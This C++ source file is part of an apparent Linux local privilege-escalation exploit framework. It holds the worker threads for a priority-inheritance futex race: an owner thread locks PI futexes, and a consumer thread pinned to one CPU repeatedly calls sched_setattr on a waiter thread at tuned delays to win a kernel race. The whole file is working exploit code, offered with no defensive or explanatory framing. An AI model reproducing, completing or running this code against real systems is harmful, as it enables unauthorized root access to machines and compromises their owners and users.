/*
 * PI race worker threads for the sigreturn_stack route.
 */

#include "race/threads.hpp"

#include "profile/model.h"
#include "session/exploit_session.hpp"

using namespace lsprivilege;

namespace lsprivilege::race {
    void *owner_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        long lock_target = support::futex_op(
            &race->target_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        if (lock_target != 0) pr_error("owner lock target errno=%d\n", errno);
        while (!race->waiter_ready.load() &&
               !race->owner_stop.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        if (race->owner_stop.load()) {
            if (lock_target == 0)
                support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
            return nullptr;
        }
        race->owner_started.store(1);
        support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        race->owner_chain_done.store(1);
        while (!race->owner_stop.load()) sleep(1);
        if (lock_target == 0)
            support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        return nullptr;
    }

    void *consumer_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        kernel::pin_to_core(static_cast<size_t>(race->consumer_cpu));
        pr_info("consumer thread running on cpu=%d\n", sched_getcpu());
        int32_t seen = 0;
        while (!race->consumer_stop.load()) {
            int32_t seq = race->consumer_go.load();
            if (seq == 0 || seq == seen) {
#if defined(__aarch64__)
                __asm__ volatile ("yield" ::: "memory");
#endif
                continue;
            }
            seen = seq;
            const uint32_t delay = race->consumer_delay_usec;
            if (delay) usleep(static_cast<useconds_t>(delay));
            int32_t tid = race->waiter_tid.load();
            race->consumer_calls.fetch_add(1);
            race->consumer_inflight.store(1);
            errno = 0;
            long sched_ret = support::sched_setattr_tid(tid, kernel::PSELECT_CONSUMER_NICE);
            if (sched_ret != 0) {
                struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
                long fret = support::futex_op(
                    &race->target_futex, FUTEX_LOCK_PI, 0, &ft, nullptr, 0);
                if (fret == 0) {
                    support::futex_op(
                        &race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
                    sched_ret = 0;
                }
            }
            if (sched_ret == 0) race->consumer_success.fetch_add(1);
            race->consumer_inflight.store(0);
            race->consumer_go.store(0);
        }
        return nullptr;
    }
} // namespace lsprivilege::race
